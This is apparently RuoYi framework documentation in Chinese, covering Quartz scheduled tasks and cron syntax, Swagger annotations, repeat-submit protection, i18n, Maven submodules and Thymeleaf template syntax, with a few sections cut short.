关于定时任务使用流程

1、后台添加定时任务处理类（支持`Bean`调用、`Class`类调用）
`Bean`调用示例：需要添加对应`Bean`注解`@Component`或`@Service`。调用目标字符串：`ryTask.ryParams('ry')`
`Class`类调用示例：添加类和方法指定包即可。调用目标字符串：`com.ruoyi.quartz.task.RyTask.ryParams('ry')`

 /**
 * 定时任务调度测试
 *
 * @author ruoyi
 */
 @Component("ryTask")
 public class RyTask
 {
 public void ryMultipleParams(String s, Boolean b, Long l, Double d, Integer i)
 {
 System.out.println(StringUtils.format("执行多参方法： 字符串类型{}，布尔类型{}，长整型{}，浮点型{}，整形{}", s, b, l, d, i));
 }

 public void ryParams(String params)
 {
 System.out.println("执行有参方法：" + params);
 }

 public void ryNoParams()
 {
 System.out.println("执行无参方法");
 }
 }

2、前端新建定时任务信息（系统监控 -> 定时任务）
任务名称：自定义，如：定时查询任务状态
任务分组：根据字典`sys_job_group`配置
调用目标字符串：设置后台任务方法名称参数
执行表达式：可查询官方`cron`表达式介绍
执行策略：定时任务自定义执行策略
并发执行：是否需要多个任务间同时执行
状态：是否启动定时任务
备注：定时任务描述信息

3、点击执行一次，测试定时任务是否正常及调度日志是否正确记录，如正常执行表示任务配置成功。

执行策略详解：
`立即执行`（所有`misfire`的任务会马上执行）打个比方，如果9点`misfire`了，在10：15系统恢复之后，9点，10点的`misfire`会马上执行
`执行一次`（会合并部分的`misfire`，正常执行下一个周期的任务）假设9，10的任务都`misfire`了，系统在10：15分起来了。只会执行一次`misfire`，下次正点执行。
`放弃执行`(所有的`misfire`不管，执行下一个周期的任务)

方法参数详解：
`字符串`（需要单引号''标识 如：`ryTask.ryParams(’ry’)`）
`布尔类型`（需要true false标识 如：`ryTask.ryParams(true)`）
`长整型`（需要L标识 如：`ryTask.ryParams(2000L)`）
`浮点型`（需要D标识 如：`ryTask.ryParams(316.50D)`）
`整型`（纯数字即可）

cron表达式语法:
[秒] [分] [小时] [日] [月] [周] [年]

说明 | 必填 | 允许填写的值 | 允许的通配符
---|---|---|---
秒 | 是 | 0-59 | , - * /
分 | 是 | 0-59 | , - * /
时 | 是 | 0-23 | , - * /
日 | 是 | 1-31 | , - * /
月 | 是 | 1-12 / JAN-DEC | , - * ? / L W
周 | 是 | 1-7 or SUN-SAT | , - * ? / L

#
年 | 是 | 1970-2099 | , - * /

通配符说明:
`*` 表示所有值。 例如:在分的字段上设置 *,表示每一分钟都会触发
`?` 表示不指定值。使用的场景为不需要关心当前设置这个字段的值。例如:要在每月的10号触发一个操作，但不关心是周几，所以需要周位置的那个字段设置为”?” 具体设置为 0 0 0 10 * ?
`-` 表示区间。例如 在小时上设置 “10-12”,表示 10,11,12点都会触发
`,` 表示指定多个值，例如在周字段上设置 “MON,WED,FRI” 表示周一，周三和周五触发
`/` 用于递增触发。如在秒上面设置”5/15” 表示从5秒开始，每增15秒触发(5,20,35,50)。 在月字段上设置’1/3’所示每月1号开始，每隔三天触发一次
`L` 表示最后的意思。在日字段设置上，表示当月的最后一天(依据当前月份，如果是二月还会依据是否是润年[leap]), 在周字段上表示星期六，相当于”7”或”SAT”。如果在”L”前加上数字，则表示该数据的最后一个。例如在周字段上设置”6L”这样的格式,则表示“本月最后一个星期五”
`W` 表示离指定日期的最近那个工作日(周一至周五). 例如在日字段上置”15W”，表示离每月15号最近的那个工作日触发。如果15号正好是周六，则找最近的周五(14号)触发, 如果15号是周未，则找最近的下周一(16号)触发.如果15号正好在工作日(周一至周五)，则就在该天触发。如果指定格式为 “1W”,它则表示每月1号往后最近的工作日触发。如果1号正是周六，则将在3号下周一触发。(注，”W”前只能设置具体的数字,不允许区间”-“)
`#` 序号(表示每月的第几个周几)，例如在周字段上设置”6#3”表示在每月的第三个周六.注意如果指定”#5”,正好第五周没有周六，则不会触发该配置(用在母亲节和父亲节再合适不过了) ；小提示：’L’和 ‘W’可以一组合使用。如果在日字段上设置”LW”,则表示在本月的最后一个工作日触发；周字段的设置，若使用英文字母是不区分大小写的，即MON与mon相同

常用表达式例子:

表达式 | 说明
---|---
0 0 2 1 * ? * | 表示在每月的1日的凌晨2点调整任务
0 15 10 ? * MON-FRI | 表示周一到周五每天上午10:15执行作业
0 15 10 ? 6L 2002-2006 | 表示2002-2006年的每个月的最后一个星期五上午10:15执行作
0 0 10,14,16 * * ? | 每天上午10点，下午2点，4点
0 0/30 9-17 * * ? | 朝九晚五工作时间内每半小时
0 0 12 ? * WED | 表示每个星期三中午12点
0 0 12 * * ? | 每天中午12点触发
0 15 10 ? * * | 每天上午10:15触发
0 15 10 * * ? | 每天上午10:15触发
0 15 10 * * ? * | 每天上午10:15触发
0 15 10 * * ? 2005 | 2005年的每天上午10:15触发
0 * 14 * * ? | 在每天下午2点到下午2:59期间的每1分钟触发
0 0/5 14 * * ? | 在每天下午2点到下午2:55期间的每5分钟触发
0 0/5 14,18 * * ? | 在每天下午2点到2:55期间和下午6点到6:55期间的每5分钟触发
0 0-5 14 * * ? | 在每天下午2点到下午2:05期间的每1分钟触发
0 10,44 14 ? 3 WED | 每年三月的星期三的下午2:10和2:44触发
0 15 10 ? * MON-FRI | 周一至周五的上午10:15触发
0 15 10 15 * ? | 每月15日上午10:15触发
0 15 10 L * ? | 每月最后一日的上午10:15触发
0 15 10 ? * 6L | 每月的最后一个星期五上午10:15触发
0 15 10 ? * 6L 2002-2005 | 2002年至2005年的每月的最后一个星期五上午10:15触发
0 15 10 ? * 6#3 | 每月的第三个星期五上午10:15触发

多模块所有定时任务的相关业务逻辑代码在`ruoyi-quartz`模块，可以自行调整或剔除

`注意：不同数据源定时任务都有对应脚本，Oracle、Mysql已经有了，其他的可自行下载执行`

## 系统接口

在现在的开发过程中还有很大一部分公司都是以口口相传的方式来进行前后端的联调，而接口文档很大一部分都只停留在了说说而已的地步，或者写了代码再写文档。 还有一点就是文档的修改，定义好的接口并不是一成不变的，可能在开发过程中文档修改不止一次的变化，这个时候就会很难受了。 只要不是强制性要求，没人会愿意写这东西，而且在写的过程中，一个字母的错误就会导致联调时候的很大麻烦，但是通过`Swagger`，我们可以省略了这一步，而且文档出错率近乎于零， 只要你在写代码的时候，稍加几个注解，文档自动生成。

1、在控制层`Controller`中添加注解来描述接口信息如:

 @Api("参数配置")
 @Controller
 @RequestMapping("/system/config")
 public class ConfigController

2、在方法中配置接口的标题信息

 @ApiOperation("查询参数列表")
 @ResponseBody
 public TableDataInfo list(Config config)
 {
 	startPage();
 	List<Config> list = configService.selectConfigList(config);
 	return getDataTable(list);
 }

3、在`系统工具-系统接口`测试相关接口

`注意：SwaggerConfig可以指定根据注解或者包名扫描具体的API`

API详细说明

作用范围 | API | 使用位置
---|---|---
协议集描述 | @Api | 用于controller类上
对象属性 | @ApiModelProperty | 用在出入参数对象的字段上
协议描述 | @ApiOperation | 用在controller的方法上
Response集 | @ApiResponses | 用在controller的方法上
Response | @ApiResponse | 用在 @ApiResponses里边
非对象参数集 | @ApiImplicitParams | 用在controller的方法上
非对象参数描述 | @ApiImplicitParam | 用在@ApiImplicitParams的方法里边
描述返回对象的意义 | @ApiModel | 用在返回对象类上

`api`标记，用在类上，说明该类的作用。可以标记一个`Controller`类做为`Swagger`文档资源，使用方式：

 @Api(value = "/user", description = "用户管理")

与`Controller`注解并列使用。 属性配置：

属性名称 | 备注
---|---
value | url的路径值
tags | 如果设置这个值、value的值会被覆盖
description | 对api资源的描述
basePath | 基本路径可以不配置
position | 如果配置多个Api 想改变显示的顺序位置
produces | For example, "application/json, application/xml"
consumes | For example, "application/json, application/xml"
protocols | Possible values: http, https, ws, wss.
authorizations | 高级特性认证时配置
hidden | 配置为true 将在文档中隐藏

`ApiOperation`标记，用在方法上，说明方法的作用，每一个`url`资源的定义,使用方式：

 @ApiOperation("获取用户信息")

与`Controller`中的方法并列使用，属性配置：

属性名称 | 备注
---|---
value | url的路径值
tags | 如果设置这个值、value的值会被覆盖
description | 对api资源的描述
basePath | 基本路径可以不配置
position | 如果配置多个Api 想改变显示的顺序位置
produces | For example, "application/json, application/xml"
consumes | For example, "application/json, application/xml"
protocols | Possible values: http, https, ws, wss.
authorizations | 高级特性认证时配置
hidden | 配置为true将在文档中隐藏
response | 返回的对象
responseContainer | 这些对象是有效的 "List", "Set" or "Map".，其他无效
httpMethod | "GET", "HEAD", "POST", "PUT", "DELETE", "OPTIONS" and "PATCH"
code | http的状态码 默认 200
extensions | 扩展属性

`ApiParam`标记，请求属性，使用方式：

 public TableDataInfo list(@ApiParam(value = "查询用户列表", required = true)User user)

与Controller中的方法并列使用，属性配置：

属性名称 | 备注
---|---
name | 属性名称
value | 属性值
defaultValue | 默认属性值
allowableValues | 可以不配置
required | 是否属性必填
access | 不过多描述
allowMultiple | 默认为false
hidden | 隐藏该属性
example | 举例子

`ApiResponse`标记，响应配置，使用方式：

 @ApiResponse(code = 400, message = "查询用户失败")

与`Controller`中的方法并列使用，属性配置：

属性名称 | 备注
---|---
code | http的状态码
message | 描述
response | 默认响应类 Void
reference | 参考ApiOperation中配置
responseHeaders | 参考 ResponseHeader 属性配置说明
responseContainer | 参考ApiOperation中配置

`ApiResponses`标记，响应集配置，使用方式:

 @ApiResponses({ @ApiResponse(code = 400, message = "无效的用户") })

与`Controller`中的方法并列使用，属性配置：

属性名称 | 备注
---|---
value | 多个ApiResponse配置

`ResponseHeader`标记，响应头设置，使用方法

 @ResponseHeader(name="head",description="响应头设计")

与`Controller`中的方法并列使用，属性配置：

属性名称 | 备注
---|---
name | 响应头名称
description | 描述
response | 默认响应类 void
responseContainer | 参考ApiOperation中配置

## 防重复提交

在接口方法上添加`@RepeatSubmit`注解即可，注解参数说明：

参数 | 类型 | 默认值 | 描述
---|---|---|---
interval | int | 5000 | 间隔时间(ms)，小于此时间视为重复提交
message | String | 不允许重复提交，请稍后再试 | 提示消息

**示例1：采用默认参数**

 @RepeatSubmit
 public AjaxResult addSave(...)
 {
 return success(...);
 }

**示例2：指定防重复时间和错误消息**

 @RepeatSubmit(interval = 1000, message = "请求过于频繁")
 public AjaxResult addSave(...)
 {
 return success(...);
 }

## 国际化支持

在我们开发WEB项目的时候，项目可能涉及到在国外部署或者应用，也有可能会有国外的用户对项目进行访问，那么在这种项目中， 为客户展现的页面或者操作的信息就需要使用不同的语言，这就是我们所说的项目国际化。 目前项目已经支持多语言国际化，接下来我们介绍如何使用。

### 后台国际化流程

1、修改`I18nConfig`设置默认语言，如默认`中文`：

 // 默认语言，英文可以设置Locale.US
 slr.setDefaultLocale(Locale.SIMPLIFIED_CHINESE);

2、修改配置`application.yml`中的`basename`国际化文件，默认是`i18n`路径下`messages`文件
（比如现在国际化文件是`xx_zh_CN.properties`、`xx_en_US.properties`，那么`basename`配置应为是`i18n/xx`

 spring:

## 新建子模块

`Maven`多模块下新建子模块流程案例。

1、新建业务模块目录，例如：`ruoyi-test`。

2、在`ruoyi-test`业务模块下新建`pom.xml`文件以及`src\main\java`，`src\main\resources`目录。

 <?xml version="1.0" encoding="UTF-8"?>
 <project xmlns="http://maven.apache.org/POM/4.0.0"
 xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
 xsi:schemaLocation="http://maven.apache.org/POM/4.0.0 http://maven.apache.org/xsd/maven-4.0.0.xsd">
 <parent>
 <artifactId>ruoyi</artifactId>
 <groupId>com.ruoyi</groupId>
 <version>x.x.x</version>
 </parent>
 <modelVersion>4.0.0</modelVersion>

 <artifactId>ruoyi-test</artifactId>

 <description>
 test系统模块
 </description>

 <dependencies>

 <dependency>
 <groupId>com.ruoyi</groupId>
 <artifactId>ruoyi-common</artifactId>
 </dependency>

 </dependencies>

 </project>

3、根目录`pom.xml`依赖声明节点`dependencies`中添加依赖

 <dependency>
 <groupId>com.ruoyi</groupId>
 <artifactId>ruoyi-test</artifactId>
 <version>${ruoyi.version}</version>
 </dependency>

4、根目录`pom.xml`模块节点`modules`添加业务模块

 <module>ruoyi-test</module>

5、`ruoyi-admin`目录`pom.xml`添加模块依赖

 <dependency>
 <groupId>com.ruoyi</groupId>
 <artifactId>ruoyi-test</artifactId>
 </dependency>

6、测试模块

在`ruoyi-test`业务模块添加`com.ruoyi.test`包，新建`TestService.java`

 public class TestService
 {
 public String helloTest()
 {
 return "hello";
 }
 }

在`ruoyi-admin`新建测试类，调用`helloTest`成功返回`hello`代表成功。

---

## Thymeleaf

`Spring Boot`中推荐使用`Thymeleaf`作为模板引擎，因为`Thymeleaf`提供了完美的`Spring MVC`支持，它是一个跟`Velocity`、`FreeMarker`类似的模板引擎，它可以完全替代`JSP`。相较与其他的模板引擎，它有如下三个极吸引人的特点

 * `Thymeleaf` 在有网络和无网络的环境下皆可运行，即它可以让美工在浏览器查看页面的静态效果，也可以让程序员在服务器查看带数据的动态页面效果。这是由于它支持`html`原型，然后在`html`标签里增加额外的属性来达到模板+数据的展示方式。浏览器解释`html`时会忽略未定义的标签属性，所以`thymeleaf`的模板可以静态地运行；当有数据返回到页面时，`Thymeleaf`标签会动态地替换掉静态内容，使页面动态显示。
 * `Thymeleaf` 开箱即用的特性。它提供标准和`Spring`标准两种方言，可以直接套用模板实现`JSTL`、`OGNL`表达式效果，避免每天套模板、改`JSTL`、改标签的困扰。同时开发人员也可以扩展和创建自定义的方言。
 * `Thymeleaf` 提供`Spring`标准方言和一个与`SpringMVC`完美集成的可选模块，可以快速的实现表单绑定、属性编辑器、国际化等功能。

## 对象使用

### 文本国际化获取

 <div th:with="num=5">
 	<p>1、普通获取方式：[[#{user.password.not.match}]]</p>
 	<p>2、传入索引方式：[[#{user.password.retry.limit.exceed(${num})}]]</p>
 </div>

### 获取变量方式

 <div>
 	<p>1、获取对象中的userName属性：[[${user.userName}]]</p>
 	<p>2、获取集合中的元素：[[${users[0].userName}]]</p>
 	<p>3、获取Map中的元素：[[${userMap['user2'].userName}]]</p>
 	<p>4、获取数组中的元素：[[${userArr[0].userName}]]</p>
 </div>

### 处理转义文本

 <div th:with="html='<h3>若依框架</h3>'">
 	<p>1、转义字符输出 <p th:text="${html}"></p>
 	<p>2、无需字符转义 <p th:utext="${html}"></p>
 </div>

### 链接表达式

 <div>
 <a th:href="@{/user/details(userId=${user.userId})}">设置单个URL参数</a>
 <a th:href="@{/user/details(userId=${user.userId},name=${user.userName})}">设置多个URL参数</a>
 <a th:href="@{/user/{userId}/details(userId=${user.userId})}">设置rest风格参数</a>
 </div>

### 数字对象

`Thymeleaf`主要使用`org.thymeleaf.expression.Numbers`这个类来处理数字，在模板中使用`#numbers`来表示这个对象。

 <div th:with="num=1000">
 	1、整数格式化
 	<p>[[${#numbers.formatInteger(num,5)}]]</p>
 	<p th:each="arrNum : ${#numbers.arrayFormatInteger(arr,5)}">[[${arrNum}]]</p>
 	<p>[[${#numbers.listFormatInteger(list,5)}]]</p>
 	<p>[[${#numbers.setFormatInteger(set,5)}]]</p>

 	2、小数格式化
 	<p>[[${#numbers.formatDecimal(10.992, 3, 2)}]]</p>
 	<p th:each="arrNum : ${#numbers.arrayFormatDecimal(arr, 3, 2)}">[[${arrNum}]]</p>
 	<p>[[${#numbers.listFormatDecimal(list, 3, 2)}]]</p>
 	<p>[[${#numbers.setFormatDecimal(set, 3, 2)}]]</p>

 	3、标识千位分隔符
 	<p>POINT使用"."作为分隔符：[[${#numbers.formatInteger(num,5,'POINT')}]]</p>
 	<p>COMMA使用","作为分隔符：[[${#numbers.formatInteger(num,5,'COMMA')}]]</p>
 	<p>WHITESPACE使用" "作为分隔符：[[${#numbers.formatInteger(num,5,'WHITESPACE')}]]</p>

 	4、货币格式化
 	<p>[[${#numbers.formatCurrency(10.99)}]]</p>
 	<p>arrayFormatCurrency、listFormatCurrency、setFormatCurrency和上面一样，就不演示了</p>

 	5、百分比格式化
 	<p>[[${#numbers.formatPercent(0.23456, 2, 3)}]]</p>
 </div>

### 字符串对象

`Thymeleaf`主要使用`org.thymeleaf.expression.Strings`这个类来处理数字，在模板中使用`#strings`来表示这个对象。

 <div th:with="html='<h3>若依框架</h3>'">
 	1、toString与length方法
 	<p>toString方法：[[${#strings.toString(user)}]]</p>
 	<p>length方法：[[${#strings.length(user)}]]</p>

 	2、非空判断与默认值处理
 	<p>isEmpty方法：[[${#strings.isEmpty(user.userName)}]]</p>
 	<p>defaultString方法：[[${#strings.defaultString(user.sex, '无性别')}]]</p>

 	3、包含判断
 	<p>contains方法：[[${#strings.contains(user.userName, '张三')}]]</p>
 	<p>containsIgnoreCase方法：[[${#strings.containsIgnoreCase(user.userName, '张三')}]]</p>
 	<p>startsWith方法：[[${#strings.startsWith(user.userName, '张')}]]</p>
 	<p>endsWith方法：[[${#strings.endsWith(user.userName, '三')}]]</p>

 	4、截取与替换
 	<p>indexOf方法：[[${#strings.indexOf('abcde', 'z')}]]</p>
 	<p>substring方法：[[${#strings.substring('abcde', 1, 3)}]]</p>
 	<p>substringAfter方法：[[${#strings.substringAfter('abcde', 'a')}]]</p>
 	<p>substringBefore方法：[[${#strings.substringBefore('abcde', 'c')}]]</p>
 	<p>replace方法：[[${#strings.replace('abcde', 'c', '1')}]]</p>

 	5、追加与拼接
 	<p>prepend方法：[[${#strings.prepend(3, 'e')}]]</p>
 	<p>append方法：[[${#strings.append('abcd', 'e')}]]</p>
 	<p>concat方法：[[${#strings.concat('abcd', 'e', 'b')}]]</p>
 	<p>concatReplaceNulls方法：[[${#strings.concatReplaceNulls('**', '123', null, 'abc')}]]</p>

 	6、分割与连接
 	<p class="text-left" th:each="array : ${#strings.arraySplit('a-b-c', '-')}">arraySplit方法：[[${array}]]</p>
 	<p>listSplit方法：[[${#strings.arrayJoin(new String[]{'a','b','c'}, '-')}]]</p>
 	<p>listSplit、setSplit、listJoin、setJoin和上面一样，就不演示了</p>

 	7、大小写转换
 	<p>toUpperCase：[[${#strings.toUpperCase('spring boot')}]]</p>
 	<p>toLowerCase：[[${#strings.toLowerCase('Spring Boot')}]]</p>
 	<p>capitalize：[[${#strings.capitalize('spring boot')}]]</p>
 	<p>unCapitalize：[[${#strings.unCapitalize('Spring boot')}]]</p>
 	<p>capitalizeWords：[[${#strings.capitalizeWords('spring boot')}]]</p>
 	<p>capitalizeWords：[[${#strings.capitalizeWords('spring-boot', '-')}]]</p>

 	8、其他处理
 	<p>trim：[[${#strings.trim(' spring boot ')}]]</p>
 	<p>abbreviate：[[${#strings.abbreviate('SpringBooot', 9)}]]</p>
 	<p>randomAlphanumeric：[[${#strings.randomAlphanumeric(5)}]]</p>
 </div>

### 日期对象

`Thymeleaf`主要使用`org.thymeleaf.expression.Dates`这个类来处理日期，在模板中使用`#dates`来表示这个对象。

 <div>
 	1、格式化日期
 	<p>[[${#dates.format(date)}]]</p>
 	<p>[[${#dates.formatISO(date)}]]</p>
 	<p>[[${#dates.format(date, 'yyyy-MM-dd HH:mm:ss')}]]</p>

 	2、获取日期字段
 	<p>获取当前的年份：[[${#dates.year(date)}]]</p>
 	<p>获取当前的月份：[[${#dates.month(date)}]]</p>
 	<p>获取当月的天数：[[${#dates.day(date)}]]</p>
 	<p>获取当前的小时：[[${#dates.hour(date)}]]</p>
 	<p>获取当前的分钟：[[${#dates.minute(date)}]]</p>
 	<p>获取当前的秒数：[[${#dates.second(date)}]]</p>
 	<p>获取当前的毫秒：[[${#dates.millisecond(date)}]]</p>
 	<p>获取当前的月份名称：[[${#dates.monthName(date)}]]</p>
 	<p>获取当前是星期几：[[${#dates.dayOfWeek(date)-1}]]</p>
 </div>

### 数组与集合对象

更多方法可以去`org.thymeleaf.expression.xxxx`查询相关源码。

 <div>
 	Thymeleaf主要使用
 	<p>org.thymeleaf.expression.Arrays</p>
 	<p>org.thymeleaf.expression.Lists</p>
 	<p>org.thymeleaf.expression.Maps</p>
 	<p>org.thymeleaf.expression.Sets</p>
 处理数组与集合对象
 </div>

## 常用语法

### 运算符

**表达式常量**

 <p><strong>字符串常量</strong> - <span th:text="'hello , word'"></span></p>
 <p><strong>数字常量</strong> - <span th:text="2019 + 2"></span></p>
 <p><strong>布尔值常量</strong> - <span th:text="${result}"></span></p>
 <p><strong>空值常量</strong> - <span th:text="${result == null}"></span></p>

**字符串拼接**

 <p><strong>方法一</strong> - <span th:text="${#strings.append('abc', 'd')}"></span></p>
 <p><strong>方法二</strong> - <span th:text="${#strings.concat('abc', 'd')}"></span></p>
 <p><strong>方法三</strong> - <span th:text="${'abc' + 'd'}"></span></p>
 <p><strong>方法四</strong> - <span th:text="'abc' + 'd'"></span></p>
 <p><strong>方法五</strong> - <span th:text="abc + d"></span></p>
 <p><strong>方法六</strong> - <span th:text="|abc| + |d|"></span></p>

**算数运算符**

 <p><strong>3 + 2 = </strong> <span th:text="${3 + 2}"></span></p>
 <p><strong>5 - 2 = </strong> <span th:text="${5 - 2}"></span></p>
 <p><strong>5 * 2 =</strong> <span th:text="${5* 2}"></span></p>
 <p><strong>5 / 2 =</strong> <span th:text="5.0 / 2"></span></p>
 <p><strong>5 % 2 =</strong> <span th:text="5 % 2"></span></p>

**关系运算符**

 <p><strong>1 > 1 = </strong> <span th:text="${1 gt 1}"></span></p>
 <p><strong>1 < 1 = </strong> <span th:text="${1 lt 1}"></span></p>
 <p><strong>1 >= 1 = </strong> <span th:text="${1 ge 1}"></span></p>
 <p><strong>1 <= 1 = </strong> <span th:text="${1 le 1}"></span></p>
 <p><strong>1 == 1 = </strong> <span th:text="${1 eq 1}"></span></p>
 <p><strong>1 != 1 = </strong> <span th:text="${1 ne 1}"></span></p>

**三目运算符**

 <p><strong>方法一</strong> <span th:text="${1 != 1} ? |条件成立| : |条件不成立|"></span></p>
 <p><strong>方法二</strong> <span th:text="${value == 'ruoyi'} ? ${value} : |默认值|"></span></p>
 <p><strong>方法三（不成立返回空）</strong> <span th:text="${1 != 1} ? |条件成立|"></span></p>

### 属性设置

 <p>1、单个属性值设置：<input type="submit" value="提交" th:attr="value=#{user.login.success}"></input></p>
 <p>2、多个属性值设置：<input type="submit" value="提交" th:attr="value=#{user.login.success},class='btn btn-primary'"></input></p>
 <p>3、设置单个HTML节点属性：<input type="submit" value="提交" th:value="#{user.login.success}"></input></p>
 <p>4、设置多个HTML节点属性：<input type="submit" value="提交" th:value="#{user.login.success}" th:class="'btn btn-primary'"></input></p>
 <p>5、属性值后面拼接：<div id="imgDiv" th:attrappend="id='-dataId'"></div></p>
 <p>6、属性值前面拼接：<div id="imgDiv" th:attrprepend="id='dataId-'"></div></p>
 <p>7、属性添加style样式：<div style="text-align: left;" th:styleappend="'color:red'">style样式</div></p>
 <p>8、属性添加class样式：<div class="btn btn-primary btn-xs" th:classappend="'btn-rounded'">class样式</div></p>

### 条件判断

 <ul th:with="value=ruoyi">
 	<li>
 		<p><strong>方法一</strong> - <span th:if="0">数字类型，如果为0，不显示</span></p>
 		<p><strong>方法二</strong> - <span th:if="false">false、off、no 不显示</span></p>
 		<select th:with="sex=1" th:switch="${sex}">
 			<option th:case="0">男</option>
 			<option th:case="1">女</option>
 		</select>
 	</li>
 </ul>

### 数据迭代

**list数据迭代**

 <table>
 	<tr th:each="user : ${users}">
 		<td th:text="${user.userName}"></td>
 	</tr>
 </table>

**map数据迭代**

 <table>
 	<tr th:each="map : ${userMap}">
 		<td th:text="${map.key}"></td>
 		<td th:text="${map.value.userName}"></td>
 	</tr>
 </table>

**数据状态对象（自定义状态对象）**

 <table class="table">
 	<thead>
 	<tr>
 		<th>用户名</th>
 		<th>从0开始的索引</th>
 		<th>从1开始的索引</th>
 		<th>数据集合大小</th>
 		<th>是否第一次迭代</th>
 		<th>是否最后一次迭代</th>
 		<th>是否偶数次迭代</th>
 		<th>是否奇数次迭代</th>
 	</tr>
 	</thead>
 	<tbody>
 	<tr th:each="user,state : ${users}">
 		<td th:text="${user.userName}"></td>
 		<td th:text="${state.index}"></td>
 		<td th:text="${state.count}"></td>
 		<td th:text="${state.size}"></td>
 		<td th:text="${state.first}"></td>
 		<td th:text="${state.last}"></td>
 		<td th:text="${state.even}"></td>
 		<td th:text="${state.odd}"></td>
 	</tr>
 	</tbody>
 </table>

**数据状态对象（默认规则 节点变量名+Stat）**

 <table class="table">
 	<thead>
 	<tr>
 		<th>用户名</th>
 		<th>从0开始的索引</th>
 		<th>从1开始的索引</th>
 		<th>数据集合大小</th>
 		<th>是否第一次迭代</th>
 		<th>是否最后一次迭代</th>
 		<th>是否偶数次迭代</th>
 		<th>是否奇数次迭代</th>
 	</tr>
 	</thead>
 	<tbody>
 	<tr th:each="user : ${users}">
 		<td th:text="${user.userName}"></td>
 		<td th:text="${userStat.index}"></td>
 		<td th:text="${userStat.count}"></td>
 		<td th:text="${userStat.size}"></td>
 		<td th:text="${userStat.first}"></td>
 		<td th:text="${userStat.last}"></td>
 		<td th:text="${userStat.even}"></td>
 		<td th:text="${userStat.odd}"></td>
 	</tr>
 	</tbody>
 </table>

### 星号表达式

 <table class="table">
 	<thead>
 	<tr>
 		<th>用户ID</th>
 		<th>用户名</th>
 	</tr>
 	</thead>
 	<tbody>
 	<tr th:each="user : ${users}" th:object="${user}">
 		<td th:text="*{userId}"></td>
 		<td th:text="*{userName}"></td>
 	</tr>
 	</tbody>
 </table>

## 模板片段

### 定义与引用模板片段

 <div th:with="year=2019">
 	<div th:with="result=true">
 		<p class="text-danger">定义与引用模板片段（~{模板名称::选择器}）</p>
 		th:insert ： 保留自己的主标签，保留th:fragment的主标签。
 		<div th:insert="~{fragment/footer.html :: copy}"></div>
 		th:replace ：不要自己的主标签，保留th:fragment的主标签。
 		<div th:replace="~{fragment/footer.html :: copy}"></div>
 		th:include ：保留自己的主标签，不要th:fragment的主标签。
 		<div th:include="~{fragment/footer.html :: copy}"></div>
 	</div>
 </div>

### 选择器的基础语法

 <div>
 	1、选择直接子节点id为footerA的div
 	<p><div th:insert="~{fragment/select.html :: /div[@id='footerA']}"></div></p>
 	2、选择全部子节点中id为footerB的div
 	<p><div th:insert="~{fragment/select.html :: //div[@id='footerB']}"></div></p>
 	3、选择class为content的span节点
 	<p><div th:insert="~{fragment/select.html :: span[@class='content']}"></div></p>
 	4、选择class为footerG的span（有多个），选出第一个
 	<p><div th:insert="~{fragment/select.html :: //span[@class='footerG'][0]}"></div></p>
 	5、选择class为footerContent并且id为footerE的span（多级筛选）
 	<p><div th:insert="~{fragment/select.html :: //div[@class='footerContent']//span[@id='footerE']}"></div></p>
 </div>

### 含有变量的的片段引用

 <div th:with="userName='张三',deptName='技术部'">
 	1、使用常量传参
 	<div th:replace="~{fragment/param.html :: welcome('张三','技术部')}"></div>
 	2、使用变量传参
 	<div th:replace="~{fragment/param.html :: welcome(${userName},${deptName})}"></div>
 	3、不传入参数情况（不会出现异常）
 	<div th:replace="~{fragment/param.html :: welcome_1}"></div>
 	4、不显示指定片段参数
 	<div th:replace="~{fragment/param.html :: welcome_1(val1='张三', val2='技术部')}"></div>
 	5、片断块引用
 	<table class="table">
 		<thead>
 		<tr>
 			<th>用户ID</th>
 			<th>用户名</th>
 		</tr>
 		</thead>
 		<tbody>
 			<th:block th:each="user : ${users}">
 			<tr>
 				<td th:text="${user.userId}"></td>
 				<td th:text="${user.userName}"></td>
 			</tr>
 			</th:block>
 		</tbody>
 	</table>
 </div>

### 删除模板

**1、普通方法**

 <p><div th:if="false">我是当前节点<div>我是子节点</div></div></p>

**2、remove删除方法（all删除包含标签和所有的子节点）**

 <table class="table">
 	<thead>
 		<tr th:remove="all">
 			<th>用户ID</th>
 			<th>用户名</th>
 		</tr>
 	</thead>
 	<tbody>
 		<th:block th:each="user : ${users}">
 		<tr>
 			<td th:text="${user.userId}"></td>
 			<td th:text="${user.userName}"></td>
 		</tr>
 		</th:block>
 	</tbody>
 </table>

**3、remove删除方法（body不包含标记删除,但删除其所有的子节点）**

 <table class="table">
 	<thead>
 		<tr th:remove="body">
 			<th>用户ID</th>
 			<th>用户名</th>
 		</tr>
 	</thead>
 	<tbody>
 		<th:block th:each="user : ${users}">
 		<tr>
 			<td th:text="${user.userId}"></td>
 			<td th:text="${user.userName}"></td>
 		</tr>
 		</th:block>
 	</tbody>
 </table>

**4、remove删除方法（tag包含标记的删除,但不删除它的子节点）**

 <table class="table">
 	<thead>
 		<tr th:remove="tag">
 			<th>用户ID</th>
 			<th>用户名</th>
 		</tr>
 	</thead>
 	<tbody>
 		<th:block th:each="user : ${users}">
 		<tr>
 			<td th:text="${user.userId}"></td>
 			<td th:text="${user.userName}"></td>
 		</tr>
 		</th:block>
 	</tbody>
 </table>

**5、all-but-first（删除所有包含标签的孩子，除了第一个）**

 <table class="table">
 	<thead>
 		<tr th:remove="all-but-first">
 			<th>用户ID</th>
 			<th>用户名</th>
 		</tr>
 	</thead>
 	<tbody>
 		<th:block th:each="user : ${users}">
 		<tr>
 			<td th:text="${user.userId}"></td>
 			<td th:text="${user.userName}"></td>
 		</tr>
 		</th:block>
 	</tbody>
 </table>

**6、none（什么也不做）**

 <table class="table">
 	<thead>
 		<tr th:remove="none">
 			<th>用户ID</th>
 			<th>用户名</th>
 		</tr>
 	</thead>
 	<tbody>
 		<th:block th:each="user : ${users}">
 		<tr>
 			<td th:text="${user.userId}"></td>
 			<td th:text="${user.userName}"></td>
 		</tr>
 		</th:block>
 	</tbody>
 </table>

### 模板注释

**1、注释可见**

**2、注释不可见**

## 内联语法

### 使用内联语法显示文本

 <div th:with="html='<h3>若依框架</h3>'">
 	1、text标签显示
 	<p><div th:text="${html}"></div></p>
 	2、内联显示
 	<p><div>[[${html}]]</div></p>
 	3、utext标签显示
 	<p><div th:utext="${html}"></div></p>
 	4、内联显示
 	<p><div>[(${html})]</div></p>
 	5、关闭内联语法
 	<p><div th:inline="none">[[${html}]]</div></p>
 </div>

### 在javascript中使用内联语法

 <script th:inline="javascript">
 	var userName = [[${user.userName}]]
 	// alert(userName);
 </script>

### 在css中使用内联语法

 <div th:with="color='red'">
